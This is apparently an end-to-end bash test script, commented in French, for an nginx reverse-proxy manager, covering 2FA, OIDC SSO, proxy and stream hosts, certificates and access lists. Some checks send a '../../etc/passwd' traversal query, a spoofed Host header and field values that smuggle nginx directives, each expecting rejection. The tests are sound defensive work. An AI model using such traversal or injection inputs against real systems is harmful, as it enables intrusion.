#!/usr/bin/env bash
# Test de bout en bout : nginx réel + RPM + IdP simulé + service amont.
# Prérequis : nginx lancé, /etc/nginx/conf.d/rpm-proxy.conf qui inclut $DATA/nginx/http.con[f]
# HELPER=1 : comme en production, RPM tourne sous « rpm-proxy » et passe par l'assistant root (deploy/rpm-proxy-helper.mjs)
set -u
export no_proxy="*" NO_PROXY="*"
cd "$(dirname "$0")/.."
DATA=${DATA:-/tmp/gd2}
export RPM_LOG_DIR=${RPM_LOG_DIR:-/tmp/gd2-logs}
ADMIN=http://127.0.0.1:8081
HELPER=${HELPER:-0}; RESTORE=
NG=$DATA/nginx; ACME=$DATA/acme; LE=/tmp/e2e-le; SOCK=/run/rpm-helper-e2e.sock
[[ $HELPER == 1 ]] && { NG=/etc/nginx/rpm-e2e; ACME=/tmp/e2e-acme; }
export FAKE_CERTBOT_LOG=/tmp/e2e-certbot.log
# RPM_TRUST_LOCAL_IPS=0 : les adresses « externes » ajoutées à lo ne deviennent pas de confiance en cours de test
ENVV="RPM_TRUST_LOCAL_IPS=0 RPM_EXPIRY_CHECK_MS=2000 RPM_HOST_SURGE_MIN_HISTORY=0 RPM_CT_API=http://127.0.0.1:9000/ct RPM_DATA_DIR=$DATA RPM_LOG_DIR=$RPM_LOG_DIR RPM_ADMIN_PORT=8081 RPM_ALLOW_INSECURE_OIDC=1 RPM_GEO_URL=http://127.0.0.1:9000/dbip-{ym}.csv.gz RPM_CERTBOT_BIN=$PWD/tests/fake-certbot.mjs RPM_LETSENCRYPT_DIR=$LE RPM_ACME_WEBROOT=$ACME"
[[ $HELPER == 1 ]] && ENVV="$ENVV RPM_NGINX_DIR=$NG RPM_HELPER_SOCKET=$SOCK"
start_rpm() {
  if [[ $HELPER == 1 ]]; then runuser -u rpm-proxy -- env $ENVV node src/index.js serve >> /tmp/e2e/rpm-proxy.log 2>&1 &
  else env $ENVV node src/index.js serve >> /tmp/e2e/rpm-proxy.log 2>&1 &
  fi
  for i in $(seq 1 30); do curl -s -o /dev/null $ADMIN/api/auth/status && break; sleep 0.3; done
}
R="--resolve app.test.lan:80:127.0.0.1 --resolve auth.test.lan:80:127.0.0.1 --resolve open.test.lan:80:127.0.0.1 --resolve go.test.lan:80:127.0.0.1"
PASS=0; FAIL=0
ok()   { echo "  ✔ $1"; PASS=$((PASS+1)); }
ko()   { echo "  ✘ $1"; FAIL=$((FAIL+1)); }
check() { if eval "$2"; then ok "$1"; else ko "$1"; fi; }

pkill -f 'node src/index.js' 2>/dev/null; pkill -f mock-idp.mjs 2>/dev/null; pkill -f echo-upstream.mjs 2>/dev/null; sleep 0.5
rm -rf "$DATA" /tmp/e2e "$LE" /tmp/e2e-acme "$FAKE_CERTBOT_LOG"; mkdir -p /tmp/e2e "$RPM_LOG_DIR"
if [[ $HELPER == 1 ]]; then
  pkill -f rpm-proxy-helper.mjs 2>/dev/null
  getent group rpm-proxy >/dev/null || groupadd --system rpm-proxy
  id rpm-proxy >/dev/null 2>&1 || useradd --system --gid rpm-proxy --groups adm --home-dir $DATA --shell /usr/sbin/nologin rpm-proxy
  rm -rf $NG $NG.prev $NG.next; install -d -o rpm-proxy -g rpm-proxy -m 750 $DATA; install -d -m 755 $ACME
  chmod 755 "$RPM_LOG_DIR"; chown -R root:root "$RPM_LOG_DIR"; touch $FAKE_CERTBOT_LOG; chmod 666 $FAKE_CERTBOT_LOG
  # sauvegarde seulement si l'inclusion n'a pas déjà été déplacée (essai précédent interrompu)
  grep -q "$NG" /etc/nginx/conf.d/rpm-proxy.conf || { cp /etc/nginx/conf.d/rpm-proxy.conf /tmp/e2e-conf.bak; cp /etc/nginx/nginx.conf /tmp/e2e-nginx.bak; }
  echo "include $NG/http.con[f];" > /etc/nginx/conf.d/rpm-proxy.conf
  sed -i "s#include [^;]*/stream.con\[f\];#include $NG/stream.con[f];#" /etc/nginx/nginx.conf
  RESTORE='cp /tmp/e2e-conf.bak /etc/nginx/conf.d/rpm-proxy.conf; cp /tmp/e2e-nginx.bak /etc/nginx/nginx.conf; nginx -s reload 2>/dev/null; pkill -f rpm-proxy-helper.mjs'
  trap "$RESTORE" EXIT
  env $ENVV RPM_NGINX_DIR=$NG node deploy/rpm-proxy-helper.mjs --listen $SOCK > /tmp/e2e-helper.log 2>&1 &
  sleep 0.8
fi
rm -f "$RPM_LOG_DIR"/*.log "$RPM_LOG_DIR"/*.log.* # journaux vierges : statistiques déterministes
node tests/mock-idp.mjs > /tmp/e2e/idp.log 2>&1 &
node tests/echo-upstream.mjs > /tmp/e2e/echo.log 2>&1 &
start_rpm
PW=$(grep 'Mot de passe' $DATA/initial-admin.txt | cut -d' ' -f5)
J=/tmp/e2e/admin.jar
api() { if [[ -n ${3:-} ]]; then curl -s -b $J -c $J -H "content-type: application/json" -X "$1" "$ADMIN$2" -d "$3"; else curl -s -b $J -c $J -X "$1" "$ADMIN$2"; fi; [[ $1 == GET ]] || sleep "${API_PAUSE:-0.1}"; }
# Attend qu une condition devienne vraie (10 s au plus, ou $2) au lieu d une pause fixe ; le contrôle qui suit tranche
attends() { local fin=$((SECONDS+${2:-10})); until eval "$1"; do (( SECONDS < fin )) || return 1; sleep 0.2; done; }

echo "== Administration locale"
check "connexion admin locale" '[[ $(api POST /api/auth/login "{\"email\":\"admin@example.com\",\"password\":\"$PW\"}") == *ok* ]]'

echo "== Double authentification (obligatoire pour les administrateurs)"
check "2FA à configurer : signalée à la connexion, reste de l API bloqué" '{ [[ $(api GET /api/auth/status) == *"\"mfaSetupRequired\":true"* ]]; } && { [[ $(api GET /api/proxy-hosts) == *"double authentification"* ]]; }'
SETUP=$(api POST /api/me/2fa/setup)
MFA_SECRET=$(echo "$SETUP" | node -pe "JSON.parse(require('fs').readFileSync(0)).secret.replace(/ /g,'')")
check "configuration : clé et QR code fournis" '[[ $SETUP == *"otpauth://totp/RPM:admin%40example.com?secret="* && $SETUP == *"<svg"* ]]'
check "activation : code faux refusé" '[[ $(api POST /api/me/2fa/enable "{\"code\":\"000000\"}") == *"Code incorrect"* ]]'
ENABLE=$(api POST /api/me/2fa/enable "{\"code\":\"$(node tests/totp-code.mjs $MFA_SECRET)\"}")
RC1=$(echo "$ENABLE" | node -pe "JSON.parse(require('fs').readFileSync(0)).recoveryCodes[0]")
check "activation : 10 codes de secours" '[[ $(echo "$ENABLE" | node -pe "JSON.parse(require(\"fs\").readFileSync(0)).recoveryCodes.length") == 10 ]]'
check "activée : l API redevient accessible" '[[ $(api GET /api/auth/status) == *"\"mfaSetupRequired\":false"* && $(api GET /api/proxy-hosts) == "["* ]]'
check "obligatoire : désactivation impossible" '[[ $(api POST /api/me/2fa/disable "{\"password\":\"$PW\",\"code\":\"123456\"}") == *"obligatoire"* ]]'
J2=/tmp/e2e/mfa.jar
T=$(curl -s -c $J2 -H "content-type: application/json" -d "{\"email\":\"admin@example.com\",\"password\":\"$PW\"}" $ADMIN/api/auth/login)
TICKET=$(echo "$T" | node -pe "JSON.parse(require('fs').readFileSync(0)).ticket")
check "connexion : mot de passe seul insuffisant (code demandé, pas de session)" '[[ $T == *"\"mfaRequired\":true"* && $(curl -s -b $J2 $ADMIN/api/auth/status) == *"\"authenticated\":false"* ]]'
check "connexion : code faux refusé" '[[ $(curl -s -c $J2 -H "content-type: application/json" -d "{\"ticket\":\"$TICKET\",\"code\":\"000000\"}" $ADMIN/api/auth/login/2fa) == *"Code incorrect"* ]]'
C2=$(node tests/totp-code.mjs $MFA_SECRET 1)
check "connexion : bon code → session" '[[ $(curl -s -c $J2 -H "content-type: application/json" -d "{\"ticket\":\"$TICKET\",\"code\":\"$C2\"}" $ADMIN/api/auth/login/2fa) == *"\"ok\":true"* && $(curl -s -b $J2 $ADMIN/api/auth/status) == *"\"authenticated\":true"* ]]'
check "connexion : ticket à usage unique" '[[ $(curl -s -H "content-type: application/json" -d "{\"ticket\":\"$TICKET\",\"code\":\"$C2\"}" $ADMIN/api/auth/login/2fa) == *"expirée"* ]]'
T=$(curl -s -H "content-type: application/json" -d "{\"email\":\"admin@example.com\",\"password\":\"$PW\"}" $ADMIN/api/auth/login | node -pe "JSON.parse(require('fs').readFileSync(0)).ticket")
check "code déjà utilisé refusé (pas de rejeu)" '[[ $(curl -s -H "content-type: application/json" -d "{\"ticket\":\"$T\",\"code\":\"$C2\"}" $ADMIN/api/auth/login/2fa) == *"Code incorrect"* ]]'
check "code de secours accepté une fois" '[[ $(curl -s -H "content-type: application/json" -d "{\"ticket\":\"$T\",\"code\":\"$RC1\"}" $ADMIN/api/auth/login/2fa) == *"\"recoveryLeft\":9"* ]]'
T=$(curl -s -H "content-type: application/json" -d "{\"email\":\"admin@example.com\",\"password\":\"$PW\"}" $ADMIN/api/auth/login | node -pe "JSON.parse(require('fs').readFileSync(0)).ticket")
check "code de secours réutilisé refusé" '[[ $(curl -s -H "content-type: application/json" -d "{\"ticket\":\"$T\",\"code\":\"$RC1\"}" $ADMIN/api/auth/login/2fa) == *"Code incorrect"* ]]'
check "trop d essais : ticket annulé" 'for i in 1 2 3 4; do curl -s -o /dev/null -H "content-type: application/json" -d "{\"ticket\":\"$T\",\"code\":\"111111\"}" $ADMIN/api/auth/login/2fa; done; [[ $(curl -s -H "content-type: application/json" -d "{\"ticket\":\"$T\",\"code\":\"$RC1\"}" $ADMIN/api/auth/login/2fa) == *"expirée"* ]]'
check "état visible dans la liste des comptes" '[[ $(api GET /api/users) == *"\"email\":\"admin@example.com\""*"\"mfa\":true"* ]]'
check "jeton d API : non concerné par la 2FA" 'TK2=$(api POST /api/tokens "{\"name\":\"2FA e2e\"}" | grep -o "\"token\":\"rpm_[^\"]*\"" | cut -d\" -f4); [[ $(curl -s -H "Authorization: Bearer $TK2" $ADMIN/api/proxy-hosts) == "["* ]]'
check "règle : valeur invalide refusée" '[[ $(api PUT /api/settings/security "{\"mfaRequired\":\"parfois\"}") == *"invalide"* ]]'

check "mauvais mot de passe refusé, API protégée sans session" '{ [[ $(curl -s -H "content-type: application/json" -d "{\"email\":\"admin@example.com\",\"password\":\"x\"}" $ADMIN/api/auth/login) == *incorrects* ]]; } && { [[ $(curl -s -o /dev/null -w "%{http_code}" $ADMIN/api/proxy-hosts) == 401 ]]; }'

echo "== Proxy host public"
api POST /api/proxy-hosts '{"domains":"open.test.lan","forwardHost":"127.0.0.1","forwardPort":9000,"blockExploits":true}' > /dev/null
check "proxy public répond avec X-Forwarded-Host" '{ [[ $(curl -s $R http://open.test.lan/hello) == *\"path\":\"/hello\"* ]]; } && { [[ $(curl -s $R http://open.test.lan/) == *x-forwarded-host\":\"open.test.lan* ]]; }'
check "block exploits" '[[ $(curl -s -o /dev/null -w "%{http_code}" $R "http://open.test.lan/?a=../../etc/passwd") == 403 ]]'

echo "== Emplacement avec chemin dans le champ hôte (comme NPM)"
api POST /api/proxy-hosts '{"domains":"loc.test.lan","forwardHost":"127.0.0.1","forwardPort":9000,"locations":[{"path":"/ad","forwardScheme":"http","forwardHost":"127.0.0.1/activedirectory/","forwardPort":9000}]}' > /tmp/e2e/loc.json
check "hôte/chemin découpé : /ad/x envoyé vers /activedirectory/x" '{ grep -q "\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"forwardPath\":\"/activedirectory/\"" /tmp/e2e/loc.json; } && { [[ $(curl -s --resolve loc.test.lan:80:127.0.0.1 http://loc.test.lan/ad/x) == *"\"path\":\"/activedirectory//x\""* || $(curl -s --resolve loc.test.lan:80:127.0.0.1 http://loc.test.lan/ad/x) == *"\"path\":\"/activedirectory/x\""* ]]; }'
check "chemin avec injection refusé" '[[ $(api POST /api/proxy-hosts "{\"domains\":\"loc2.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"locations\":[{\"path\":\"/x\",\"forwardHost\":\"127.0.0.1/a; return 200\",\"forwardPort\":9000}]}") == *invalide* ]]'

echo "== Extrait NPM d'Authentik (forward auth) collé tel quel"
AKBODY=$(node -e 'const fs=require("fs");console.log(JSON.stringify({domains:"ak.test.lan",forwardHost:"127.0.0.1",forwardPort:9000,advancedConfig:fs.readFileSync("tests/fixtures/authentik-npm.conf","utf8")}))')
OUT=$(api POST /api/proxy-hosts "$AKBODY")
check "configuration Authentik acceptée par nginx" '[[ $OUT == *"\"id\""* ]]'
RA="--resolve ak.test.lan:80:127.0.0.1"
check "Authentik collé tel quel : redirection, relais de l avant-poste, utilisateur transmis" '{ [[ $(curl -s -o /dev/null -w "%{redirect_url}" $RA http://ak.test.lan/page) == *"/outpost.goauthentik.io/start?rd=/page" ]]; } && { [[ $(curl -s -o /dev/null -w "%{redirect_url}" $RA "http://ak.test.lan/outpost.goauthentik.io/start?rd=/page") == https://auth.example.org/* ]]; } && { [[ $(curl -s $RA -b "ak_session=ok" http://ak.test.lan/page) == *"x-authentik-username\":\"robotboss\""* ]]; }'
check "variables NPM (\$forward_scheme, \$server, \$port) utilisables" '[[ $(curl -s $RA -b "ak_session=ok" http://ak.test.lan/x) == *"\"path\":\"/x\""* ]]'

echo "== Rejet d'une config nginx invalide"
OUT=$(api POST /api/proxy-hosts '{"domains":"bad.test.lan","forwardHost":"127.0.0.1","forwardPort":9000,"advancedConfig":"this_is_not_valid on;"}')
check "nginx -t refuse : rien n est enregistré, le site existant fonctionne" '{ [[ $OUT == *refusé* ]] && [[ $(api GET /api/proxy-hosts) != *bad.test.lan* ]]; } && { [[ $(curl -s $R http://open.test.lan/x) == *\"path\":\"/x\"* ]]; }'
check "validation du domaine et de l hôte (injection refusée)" '{ [[ $(api POST /api/proxy-hosts "{\"domains\":\"bad domain;\",\"forwardHost\":\"x\",\"forwardPort\":1}") == *invalide* ]]; } && { [[ $(api POST /api/proxy-hosts "{\"domains\":\"z.test.lan\",\"forwardHost\":\"127.0.0.1;evil\",\"forwardPort\":1}") == *invalide* ]]; }'

echo "== Configuration du SSO pour le panel"
check "test de découverte" '[[ $(api POST /api/settings/sso/test "{\"issuer\":\"http://127.0.0.1:9100\"}") == *authorization_endpoint* ]]'
check "SSO refusé sans groupe/e-mail admin" '[[ $(api PUT /api/settings/sso "{\"oidc\":{\"enabled\":true,\"issuer\":\"http://127.0.0.1:9100\",\"clientId\":\"rpm-proxy\",\"adminOrigins\":\"http://127.0.0.1:8081\"}}") == *groupe* ]]'
api PUT /api/settings/sso '{"oidc":{"enabled":true,"issuer":"http://127.0.0.1:9100","clientId":"rpm-proxy","clientSecret":"s3cret","adminGroups":"admins","adminOrigins":"http://127.0.0.1:8081"}}' > /tmp/e2e/sso.json
check "SSO : URL de retour = panel, secret non renvoyé, bouton annoncé" '{ grep -q "http://127.0.0.1:8081/api/auth/oidc/callback" /tmp/e2e/sso.json; } && { ! grep -q s3cret /tmp/e2e/sso.json; } && { [[ $(curl -s $ADMIN/api/auth/status) == *"Se connecter avec le SSO"* ]]; }'

echo "== Émetteur avec barre oblique finale (cas Authentik)"
MOCK_PORT=9101 MOCK_ISSUER_SLASH=1 node tests/mock-idp.mjs > /tmp/e2e/idp2.log 2>&1 &
attends 'curl -s -o /dev/null http://127.0.0.1:9101/'
check "test de découverte avec l'URL sans « / » final" '[[ $(api POST /api/settings/sso/test "{\"issuer\":\"http://127.0.0.1:9101\"}") == *"\"issuer\":\"http://127.0.0.1:9101/\""* ]]'
api PUT /api/settings/sso '{"oidc":{"issuer":"http://127.0.0.1:9101"}}' > /dev/null
A3=/tmp/e2e/adm3.jar; rm -f $A3
curl -s -L -c $A3 -b $A3 -o /dev/null $ADMIN/api/auth/oidc/start
check "connexion SSO réussie malgré la différence de « / »" '[[ $(curl -s -b $A3 $ADMIN/api/auth/status) == *"alice@example.org"* ]]'
check "émetteur enregistré tel que saisi, suffixe .well-known retiré" '{ [[ $(api PUT /api/settings/sso "{\"oidc\":{\"issuer\":\"http://127.0.0.1:9101/\"}}") == *"\"issuer\":\"http://127.0.0.1:9101/\""* ]]; } && { [[ $(api PUT /api/settings/sso "{\"oidc\":{\"issuer\":\"http://127.0.0.1:9101/.well-known/openid-configuration\"}}") == *"\"issuer\":\"http://127.0.0.1:9101\""* ]]; }'
api PUT /api/settings/sso '{"oidc":{"issuer":"http://127.0.0.1:9100"}}' > /dev/null
check "émetteur réellement différent : message explicite" '[[ $(api POST /api/settings/sso/test "{\"issuer\":\"http://localhost:9101\"}") == *"Saisissez exactement"* ]]'
pkill -n -f "tests/mock-idp.mjs" 2>/dev/null  # arrête le fournisseur simulé du port 9101 (le plus récent)

echo "== Connexion SSO au panel"
curl -s http://127.0.0.1:9100/set-user?u=alice > /dev/null
A=/tmp/e2e/adm.jar; rm -f $A
H=$(curl -s -o /dev/null -D - -c $A -b $A $ADMIN/api/auth/oidc/start)
check "départ SSO : 302 vers l IdP, redirect_uri = panel, PKCE S256, cookie HttpOnly" '{ [[ $H == *"127.0.0.1:9100/authorize"* ]]; } && { [[ $H == *"redirect_uri=http%3A%2F%2F127.0.0.1%3A8081%2Fapi%2Fauth%2Foidc%2Fcallback"* ]]; } && { [[ $H == *"code_challenge_method=S256"* ]]; } && { [[ $H == *"rpm_oidc_state="*"HttpOnly"* ]]; }'
rm -f $A
FINAL=$(curl -s -L -c $A -b $A -o /dev/null -w '%{url_effective}' $ADMIN/api/auth/oidc/start)
check "retour SSO : alice (groupe admins) connectée et accède à l API" '{ [[ $FINAL == "http://127.0.0.1:8081/#/" ]]; } && { [[ $(curl -s -b $A $ADMIN/api/auth/status) == *"alice@example.org"* ]]; } && { [[ $(curl -s -o /dev/null -w "%{http_code}" -b $A $ADMIN/api/proxy-hosts) == 200 ]]; }'
check "compte admin SSO créé automatiquement (nom accentué conservé)" '{ [[ $(api GET /api/users) == *"\"sso\":true"* ]]; } && { [[ $(api GET /api/users) == *"Alice Lefèvre"* ]]; }'
# Retour sans le cookie d état (autre navigateur / attaque CSRF de connexion)
LOC=$(curl -s -o /dev/null -D - $ADMIN/api/auth/oidc/start | grep -i '^location' | tr -d '\r' | cut -d' ' -f2)
CB=$(curl -s -o /dev/null -D - "$LOC" | grep -i '^location' | tr -d '\r' | cut -d' ' -f2)
check "callback sans cookie d état ou state inconnu refusé" '{ [[ $(curl -s -o /dev/null -D - "$CB") == *"login?error="* ]]; } && { [[ $(curl -s -o /dev/null -D - "$ADMIN/api/auth/oidc/callback?code=x&state=y") == *"login?error="* ]]; }'
curl -s http://127.0.0.1:9100/set-user?u=bob > /dev/null
B=/tmp/e2e/adm2.jar; rm -f $B
OUT=$(curl -s -L -c $B -b $B -w '\n%{http_code}' $ADMIN/api/auth/oidc/start)
check "bob (aucun rôle) refusé, sans session" '{ [[ $OUT == *"aucun r"* && $OUT == *403 ]]; } && { [[ $(curl -s -b $B $ADMIN/api/auth/status) == *"authenticated\":false"* ]]; }'
api PUT /api/settings/sso '{"oidc":{"managerGroups":"invites"}}' >/dev/null
curl -s http://127.0.0.1:9100/set-user?u=bob > /dev/null; B=/tmp/e2e/bob-mgr.jar; rm -f $B
curl -s -L -c $B -b $B -o /dev/null $ADMIN/api/auth/oidc/start
check "groupe SSO « invites » → bob connecté en Gestionnaire" '[[ $(curl -s -b $B $ADMIN/api/auth/status) == *"\"role\":\"manager\""* ]]'
api PUT /api/settings/sso '{"oidc":{"managerGroups":""}}' >/dev/null
check "adresse du panel non autorisée refusée" '[[ $(curl -s -o /dev/null -D - -H "Host: evil.example" $ADMIN/api/auth/oidc/start) == *"login?error="* ]]'
api PUT /api/settings/sso '{"oidc":{"adminEmails":"bob@example.org"}}' > /dev/null
rm -f $B; curl -s -L -c $B -b $B -o /dev/null $ADMIN/api/auth/oidc/start
check "bob autorisé par e-mail" '[[ $(curl -s -b $B $ADMIN/api/auth/status) == *"bob@example.org"* ]]'
api PUT /api/users/$(api GET /api/users | node -e 'let s="";process.stdin.on("data",d=>s+=d).on("end",()=>console.log(JSON.parse(s).find(u=>u.email=="bob@example.org").id))') '{"disabled":true}' > /dev/null
check "compte désactivé → session coupée" '[[ $(curl -s -o /dev/null -w "%{http_code}" -b $B $ADMIN/api/proxy-hosts) == 401 ]]'
rm -f $B; OUT=$(curl -s -L -c $B -b $B $ADMIN/api/auth/oidc/start)
check "compte désactivé → SSO refusé" '[[ $OUT == *"désactivé"* ]]'
check "désactiver le mot de passe exige d être passé par le SSO" '[[ $(api PUT /api/settings/sso "{\"localLoginEnabled\":false}") == *"au moins une fois"* ]]'
curl -s -b $A -c $A -H "content-type: application/json" -X PUT -d '{"localLoginEnabled":false}' $ADMIN/api/settings/sso > /dev/null
check "connexion par mot de passe désactivée" '[[ $(curl -s -H "content-type: application/json" -d "{\"email\":\"admin@example.com\",\"password\":\"$PW\"}" $ADMIN/api/auth/login) == *désactivée* ]]'
curl -s -b $A -c $A -H "content-type: application/json" -X PUT -d '{"localLoginEnabled":true}' $ADMIN/api/settings/sso > /dev/null

echo "== Redirection, stream, certificat importé"
api POST /api/redirection-hosts '{"domains":"go.test.lan","forwardDomain":"example.org","forwardCode":302}' >/dev/null
check "redirection 302 avec chemin" '[[ $(curl -s -o /dev/null -D - $R http://go.test.lan/a/b?c=1) == *"Location: http://example.org/a/b?c=1"* ]]'
api POST /api/streams '{"incomingPort":19000,"forwardHost":"127.0.0.1","forwardPort":9000}' >/dev/null
check "stream TCP 19000 → 9000" '[[ $(curl -s http://127.0.0.1:19000/s) == *"\"path\":\"/s\""* ]]'
check "port réservé refusé" '[[ $(api POST /api/streams "{\"incomingPort\":443,\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000}") == *réservé* ]]'
openssl req -x509 -newkey rsa:2048 -nodes -keyout /tmp/e2e/k.pem -out /tmp/e2e/c.pem -days 30 -subj "/CN=open.test.lan" -addext "subjectAltName=DNS:open.test.lan,DNS:auth.test.lan" 2>/dev/null
BODY=$(node -e 'const fs=require("fs");console.log(JSON.stringify({provider:"custom",niceName:"Test",certificate:fs.readFileSync("/tmp/e2e/c.pem","utf8"),certificateKey:fs.readFileSync("/tmp/e2e/k.pem","utf8")}))')
CID=$(api POST /api/certificates "$BODY" | grep -o '"id":[0-9]*' | head -1 | cut -d: -f2)
check "certificat importé (domaines lus)" '[[ $(api GET /api/certificates) == *"open.test.lan"* ]]'
OID=$(api GET /api/proxy-hosts | node -e 'let s="";process.stdin.on("data",d=>s+=d).on("end",()=>console.log(JSON.parse(s).find(h=>h.domains[0]=="open.test.lan").id))')
api PUT /api/proxy-hosts/$OID "{\"domains\":\"open.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"certificateId\":$CID,\"sslForced\":true,\"hsts\":true}" > /dev/null
check "HTTPS forcé avec HSTS, challenge ACME toujours servi" '{ [[ $(curl -s -o /dev/null -D - $R http://open.test.lan/z) == *"https://open.test.lan/z"* ]]; } && { [[ $(curl -sk -D - --resolve open.test.lan:443:127.0.0.1 https://open.test.lan/q) == *"strict-transport-security"* ]] || [[ $(curl -sk -D - --resolve open.test.lan:443:127.0.0.1 https://open.test.lan/q) == *"Strict-Transport-Security"* ]]; } && { mkdir -p $ACME/.well-known/acme-challenge && echo tok > $ACME/.well-known/acme-challenge/t1 && [[ $(curl -s $R http://open.test.lan/.well-known/acme-challenge/t1) == tok ]]; }'
check "domaine inconnu en HTTPS : poignée de main rejetée" '! curl -sk --resolve nope.test.lan:443:127.0.0.1 https://nope.test.lan/ -o /dev/null'
check "certificat utilisé non supprimable" '[[ $(api DELETE /api/certificates/$CID) == *utilisé* ]]'

echo "== Stream avec SSL (terminaison TLS, comme NPM)"
api POST /api/streams "{\"incomingPort\":19001,\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"certificateId\":$CID}" >/dev/null
check "stream TLS : TLS terminé, certificat importé présenté, clair refusé" '{ [[ $(curl -sk https://127.0.0.1:19001/tls) == *"\"path\":\"/tls\""* ]]; } && { [[ $(echo | openssl s_client -connect 127.0.0.1:19001 2>/dev/null | openssl x509 -noout -subject 2>/dev/null) == *open.test.lan* ]]; } && { [[ $(curl -s -m 3 http://127.0.0.1:19001/x) != *"\"path\""* ]]; }'
check "stream TLS : cache de sessions TLS déclaré dans le bloc stream" 'grep -q "ssl_session_cache shared:RpmStreamSSL" $NG/stream.conf'
check "stream UDP seul avec certificat refusé" '[[ $(api POST /api/streams "{\"incomingPort\":19002,\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"tcp\":false,\"udp\":true,\"certificateId\":$CID}") == *"applique qu"* && $(api GET /api/streams) != *19002* ]]'
check "stream TCP+UDP avec certificat : UDP sans TLS dans un bloc séparé" 'SID=$(api GET /api/streams | node -e "let s=\"\";process.stdin.on(\"data\",d=>s+=d).on(\"end\",()=>console.log(JSON.parse(s).find(x=>x.incomingPort==19001).id))") && api PUT /api/streams/$SID "{\"incomingPort\":19001,\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"udp\":true,\"certificateId\":$CID}" >/dev/null && grep -q "listen 19001 udp;" $NG/stream/$SID.conf && grep -q "listen 19001 ssl;" $NG/stream/$SID.conf && [[ $(curl -sk https://127.0.0.1:19001/u) == *"\"path\":\"/u\""* ]]'
check "certificat utilisé par un stream : suppression refusée et stream cité" '[[ $(api DELETE /api/certificates/$CID) == *"stream 19001"* ]]'
check "stream SSL : certificat inexistant refusé" '[[ $(api POST /api/streams "{\"incomingPort\":19003,\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"certificateId\":99999}") == *inexistant* ]]'

echo "== Proxy amont de confiance (HTTPS terminé avant RPM)"
check "sans déclaration : X-Forwarded-Proto ignoré (redirection HTTPS)" '[[ $(curl -s -o /dev/null -w "%{redirect_url}" $R -H "X-Forwarded-Proto: https" http://open.test.lan/p) == https://open.test.lan/p ]]'
api PUT /api/settings/general '{"trustedProxies":"127.0.0.1/32"}' > /dev/null
check "proxy de confiance déclaré : pas de boucle, X-Forwarded-Proto et vraie IP transmis" '{ [[ $(curl -s -o /dev/null -w "%{http_code}" $R -H "X-Forwarded-Proto: https" http://open.test.lan/p) == 200 ]]; } && { [[ $(curl -s $R -H "X-Forwarded-Proto: https" http://open.test.lan/p) == *"x-forwarded-proto\":\"https"* ]]; } && { [[ $(curl -s $R -H "X-Forwarded-Proto: https" -H "X-Forwarded-For: 203.0.113.9" http://open.test.lan/p) == *"x-real-ip\":\"203.0.113.9"* ]]; }'
check "déclaré : une requête réellement en HTTP reste redirigée" '[[ $(curl -s -o /dev/null -w "%{redirect_url}" $R http://open.test.lan/p) == https://open.test.lan/p ]]'
check "proxy de confiance invalide refusé" '[[ $(api PUT /api/settings/general "{\"trustedProxies\":\"0.0.0.0/0; deny\"}") == *invalide* ]]'
api PUT /api/settings/general '{"trustedProxies":""}' > /dev/null

echo "== Exception au « Forcer SSL » (proxy qui joint RPM en HTTP)"
api PUT /api/settings/general '{"sslBypass":{"presets":["cloudflare"],"ranges":"127.0.0.1/32"}}' > /dev/null
check "plage exemptée : pas de redirection HTTPS, nginx -t valide (IPv4 + IPv6 Cloudflare)" '{ [[ $(curl -s -o /dev/null -w "%{http_code}" $R http://open.test.lan/p) == 200 ]]; } && grep -q "2606:4700::/32 1;" $NG/global.conf'
check "exemption : pas de X-Forwarded-Proto https inventé pour le service" '[[ $(curl -s $R http://open.test.lan/p) != *"x-forwarded-proto\":\"https"* ]]'
check "exception : plage invalide ou 0.0.0.0/0 refusée" '{ [[ $(api PUT /api/settings/general "{\"sslBypass\":{\"ranges\":\"10.0.0.0/8; deny\"}}") == *invalide* ]]; } && { [[ $(api PUT /api/settings/general "{\"sslBypass\":{\"ranges\":\"0.0.0.0/0\"}}") == *Internet* ]]; } && { [[ $(api PUT /api/settings/general "{\"sslBypass\":{\"presets\":[\"x\"]}}") == *inconnu* ]]; }'
api PUT /api/settings/general '{"sslBypass":{"presets":[],"ranges":""}}' > /dev/null
check "exception retirée : redirection HTTPS rétablie" '[[ $(curl -s -o /dev/null -w "%{redirect_url}" $R http://open.test.lan/p) == https://open.test.lan/p ]]'

echo "== Listes d'accès"
AL=$(api POST /api/access-lists '{"name":"Test","satisfyAny":false,"items":[{"username":"marie","password":"MotDePasse-123"}],"clients":[{"directive":"allow","address":"127.0.0.1"}]}')
ALID=$(echo "$AL" | grep -o '"id":[0-9]*' | head -1 | cut -d: -f2)
check "liste d'accès créée (hash non renvoyé)" '[[ -n $ALID && $AL != *"\$6\$"* && $AL != *MotDePasse* ]]'
OID=$(api GET /api/proxy-hosts | node -e 'let s="";process.stdin.on("data",d=>s+=d).on("end",()=>console.log(JSON.parse(s).find(h=>h.domains[0]=="open.test.lan").id))')
api PUT /api/proxy-hosts/$OID "{\"domains\":\"open.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"accessListId\":$ALID}" > /dev/null
check "sans identifiants ou mauvais mot de passe → 401" '{ [[ $(curl -s -o /dev/null -w "%{http_code}" $R http://open.test.lan/) == 401 ]]; } && { [[ $(curl -s -o /dev/null -w "%{http_code}" $R -u marie:faux http://open.test.lan/) == 401 ]]; }'
check "bons identifiants + IP autorisée → 200, Authorization retiré" '{ [[ $(curl -s -o /dev/null -w "%{http_code}" $R -u marie:MotDePasse-123 http://open.test.lan/) == 200 ]]; } && { [[ $(curl -s $R -u marie:MotDePasse-123 http://open.test.lan/) != *authorization* ]]; }'
api PUT /api/access-lists/$ALID '{"name":"Test","satisfyAny":false,"items":[{"username":"marie","password":""}],"clients":[{"directive":"deny","address":"127.0.0.1"}]}' > /dev/null
check "mot de passe conservé si laissé vide" '[[ $(curl -s -o /dev/null -w "%{http_code}" $R -u marie:MotDePasse-123 http://open.test.lan/) == 403 ]]'
api PUT /api/access-lists/$ALID '{"name":"Test","satisfyAny":true,"passAuth":true,"items":[{"username":"marie","password":""}],"clients":[{"directive":"deny","address":"127.0.0.1"}]}' > /dev/null
